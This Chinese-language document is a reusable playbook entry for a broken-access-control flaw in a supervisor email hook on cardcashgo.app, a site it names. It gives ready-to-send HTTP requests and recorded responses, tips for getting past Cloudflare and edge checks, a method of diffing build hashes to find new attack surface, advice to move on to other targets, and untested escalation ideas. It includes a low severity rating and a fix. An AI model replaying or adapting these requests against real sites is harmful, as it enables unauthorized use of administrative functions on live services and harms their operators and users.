# cardcashgo.app /_serverFn/d123fcfe supervisor 后台「账号限制提醒邮件」钩子缺角色门

## 一、适用面（这条能复用到什么目标）

一类平台的前端框架（TanStack Start / SolidStart 系）会把**后台管理动作**同样编译成
`POST /_serverFn/<64-hex hash>` 的 RPC 端点，body 走 seroval 序列化，靠 `x-tsr-serverFn: true` 区分。
前端只做了路由级/组件级隐藏（普通用户看不到入口），但服务端 handler 里**没有 `user_roles` 角色校验**时，
任意登录账号就能直接命中后台命名空间的方法。

本条的漏洞形态：认证门（已登录）在，角色门（staff/supervisor）**不在**。

## 二、前置条件

1. 一个**免费自助注册**的普通账号，`user_roles = [{"role":"user"}]`，完成邮箱验证即可；无需 staff/admin。
2. 前端公开的 anon JWT（apikey）：从 `/assets/client-*.js` 或 `/.well-known/oauth-protected-resource` 现取，随构建轮换。
3. 目标 ServerFn 的 hash：从客户端 chunk（本例 `/assets/supervisor-portal-*.js`）里取，**64 位十六进制**、随构建轮换。
   **不要抄本文的旧 hash**。更快的定位法：同一路径取两次构建的 hash 全集做 diff，差分出的新增 handler 就是新攻击面
   （本次 6 个候选 handler 即由 `extract_diff.json` 比对得出）。
4. 请求头三件套缺一不可：`x-tsr-serverFn: true`、`Origin` 与 `Referer` 均为 `https://<FRONTEND_HOST>`、
   **桌面浏览器 UA**。缺 UA 会被 Cloudflare 直接回 `403 error 1010`（典型假阴性）；缺前两者会被边缘层拦。
5. 执行机必须 `curl --noproxy '*'` 直连（或 requests `trust_env=False`）。走本地代理会得到被改写的响应。
6. body 用 seroval 编码，不是裸 JSON。

## 三、步骤 0：契约收敛（空 payload，看有没有前置角色门）

```
POST /_serverFn/d123fcfe822d7b29dfa49b8b58d2da28bb889af04de1cd322418dc6ae1714b0a HTTP/1.1
Host: www.cardcashgo.app
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
x-tsr-serverFn: true
Origin: https://www.cardcashgo.app
Referer: https://www.cardcashgo.app/
Content-Type: application/json
Authorization: Bearer <USER_ACCESS_TOKEN>

{"t":10,"i":0,"p":{"k":["data"],"v":[{"t":10,"i":1,"p":{"k":[],"v":[]},"o":0}]},"f":127,"m":[]}
```

实测：

```
HTTP 200
{"t":10,"i":0,"p":{"k":["result","error","context"],"v":[
  {"t":2,"s":1},
  {"t":25,"i":1,"s":{"message":{"t":1,"s":"[...invalid_type...path:[\"user_id\"]...]"}},"c":"$TSR/Error"},
  ...
]}}
```

判据：返回的是 **zod 校验原文**（`path:["user_id"]`、`expected string`），而不是 `Forbidden`。
⇒ 请求已经穿过认证中间件、进入 handler 体，**handler 内没有前置角色检查**。
（如果这一步就返回 Forbidden，说明该构建已经补了角色门，本漏洞不成立。）

## 四、步骤 1【核心】普通账号调用后台发信钩子

```
POST /_serverFn/d123fcfe822d7b29dfa49b8b58d2da28bb889af04de1cd322418dc6ae1714b0a HTTP/1.1
Host: www.cardcashgo.app
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
x-tsr-serverFn: true
Origin: https://www.cardcashgo.app
Referer: https://www.cardcashgo.app/
Content-Type: application/json
Authorization: Bearer <普通账号 A1 的 access_token，user_roles=[{"role":"user"}]>

{"t":10,"i":0,"p":{"k":["data"],"v":[{"t":10,"i":1,"p":{"k":["user_id"],"v":[{"t":1,"s":"<自身 sub UUID>"}]},"o":0}]},"f":127,"m":[]}
```

实测：

```
HTTP 200
{"t":10,"i":0,"p":{"k":["result","error","context"],"v":[
  {"t":10,"i":1,"p":{"k":["sent"],"v":[{"t":0,"s":0}]},"o":0},
  {"t":2,"s":1},
  {"t":11,"i":2,"p":{"k":[],"v":[]},"o":0}
]}}
```

即 `result = {"sent":0}`，**无 Forbidden**。普通 user 与 admin 拿到的是同一种 HTTP 200 业务响应，
授权门缺失成立。

## 五、步骤 2：跨账号 / 跨目标复现（排除个体问题）

```
A4 token + {"user_id":"<A1 的 sub>"}                        → 200 {"sent":0}（逐字节同构）
A1 token + {"user_id":"11111111-2222-4333-8444-555555555555"} → 200 {"sent":0}（随机 UUID）
A1 token + {"user_id":"99999999-9999-4999-8999-999999999999"} → 200 {"sent":0}（不存在的 UUID）
```

⇒ 无对象级分叉、无目标存在性 oracle。任何合法 UUID 都进同一个分支。

## 六、步骤 3：阴性对照（**这条最重要，用来证明"该有门而未设"**）

anon 同 hash：

```
HTTP 200 {"t":25,"s":{"message":{"t":1,"s":"Unauthorized: Invalid token"}},"c":"$TSR/Error"}
```

⇒ 只有认证中间件在拦，登录即过，角色门确实不存在。

同批 6 个新增 handler 对 A1/A4 的对照：

| hash 前缀 | 普通账号（role=user）的响应 | 判读 |
|---|---|---|
| 080cf3bb | 空 payload 即 `Forbidden` | 角色门在 handler 之前 |
| 518f5f（control channel） | 空 payload 即 `Forbidden` | 角色门在 handler 之前 |
| aa9dba1e | 过 zod 后 `Forbidden` | handler 内有角色检查 |
| 751681bb | 过 zod 后 `Forbidden` | handler 内有角色检查 |
| 0299a722 | `{ok:false,"You don't have security review access"}` | 业务级权限门 |
| **d123fcfe** | **空 payload 回 zod 原文；带 user_id 回 200 {"sent":0}** | **无门** |

⇒ 同一份构建文件里同族的 admin handler 都有角色门，仅此一个没有，属实现遗漏。
**没有这张表就只能是"疑似越权"；有了它才是"确证的漏配"。**

## 七、步骤 4：静态定位真实业务位点（证明是后台钩子，不是公开接口）

`/assets/supervisor-portal-DH5r4aQg.js`：

```js
var Jr = i({ method:`POST` })
  .middleware([a])                                  // 只有认证中间件，没有 role middleware
  .handler(r(`d123fcfe822d7b29dfa49b8b58d2da28bb889af04de1cd322418dc6ae1714b0a`));

function Yr(e){
  e && Jr({ data: { user_id: e } })
      .catch(() => T.warning(`Saved, but the email to the user could not be sent`));
}

// 调用点
await Xr('admin_apply_restriction', { ... });
T.success('Restriction applied');
t && Yr(e);
```

语义：**管理员施加账号限制成功后，给被限制用户发一封提醒邮件**；前端失败时只降级成 warning。
这个静态证据把"能调用"钉成"后台业务钩子"，而不是一个无关的无害 RPC。

## 八、判据汇总

| 检查 | 成立时的期望 | 本次实测 |
|---|---|---|
| 空 payload 不被角色门拦 | 回 zod 原文（`path:["user_id"]`） | ✅ |
| 普通 user 得到业务响应 | HTTP 200 + `{"sent":0}`，非 Forbidden | ✅ |
| 换账号 / 换 UUID 同构 | 逐字节同构，无存在性分叉 | ✅ |
| anon 被拦 | `Unauthorized: Invalid token` | ✅ |
| 同批 admin handler 被拦 | 5/5 Forbidden 或 "no access" | ✅（仅此 hash 通过）|
| 静态调用点属后台语义 | `admin_apply_restriction` 之后才调 | ✅ |
| **是否真的发出邮件** | **`sent` > 0 或收件箱有信** | **❌ 恒 0** |

## 九、影响边界（为什么定 low，以及潜在升级面）

1. **授权缺口确证**：普通 user 与 admin 拿到同一个 HTTP200 业务响应，handler 内零角色校验；同批 6 个中唯一无门者。
2. **定级限制**：实测恒 `{"sent":0}` —— 对自身、随机、不存在三种 UUID 无差异；未发出任何邮件；
   `notification_events` 前后 `count=exact` 均 `*/0`（`planned` 为 `*/51`，是估算值不是真实行数）；
   该表列集经 `42703` 报错收敛为 `id / email_status / in_app_status / event_type / sent_at / error_message / created_at`
   （**无 user_id / recipient_email / template 列**）。故"可调用"没有升级成"可发信"。
3. **潜在升级面（本轮未闭合）**：`sent` 恒 0 提示该钩子依赖"存在待发通知事件"这一前置。
   若能自造 `notification_events` 行，则可变成"任意用户驱动平台官方邮件通道"。
   未测方向：event_type 枚举注入 / 批量 user_id 数组 / email 直填。
4. 未对真实第三方收件人投递（意图纪律：只用自建账号自身 uid 与随机 UUID），也未观察到邮件到达。

## 十、失败时的常见原因

- `404` / `Server action not found`：ServerFn hash 随构建轮换，重新从前端 chunk 取。
- `400` zod `expected string`：body 不是 seroval 形态，或漏了 `Content-Type: application/json`。
- `403 error 1010`：缺浏览器 UA（Cloudflare 的 UA 指纹拦截），这是最常见的假阴性。
- `403` HTML 页面：缺 `x-tsr-serverFn: true` 或 `Origin`/`Referer` 不同源。
- 返回 `Forbidden`：本次构建已加角色门（说明漏洞已修），换 hash 或换目标。
- `"sent":0` 恒为 0：不是失败，是**影响面上限**，说明前置通知事件不存在。

## 十一、修复建议

在该 handler 的 middleware 链上补角色中间件（`requireRole("supervisor","admin")`），
或至少在 handler 体内先读调用者的 `user_roles` 并拒绝非 staff 身份；
同时把"仅 admin 可触达"的后台钩子统一收敛到同一条受保护的路由前缀，避免逐个 handler 手工挂门。

## 十二、与同族条目的关系

- `cardcashgo-serverfn-confirm-payment-escrow-funding-gate-miss`：另一个洞，属**业务前置校验缺失**（escrow_funded=false 仍能推进状态），不是角色门缺失。两者不要混为一条。
- `supabase-gotrue-auth-v1-factors-…`、`supabase-p2p-mark-paid-…`：同目标 Supabase 侧条目，本条只涉前端 ServerFn 层，可组合使用（例如取 aal2 会话）。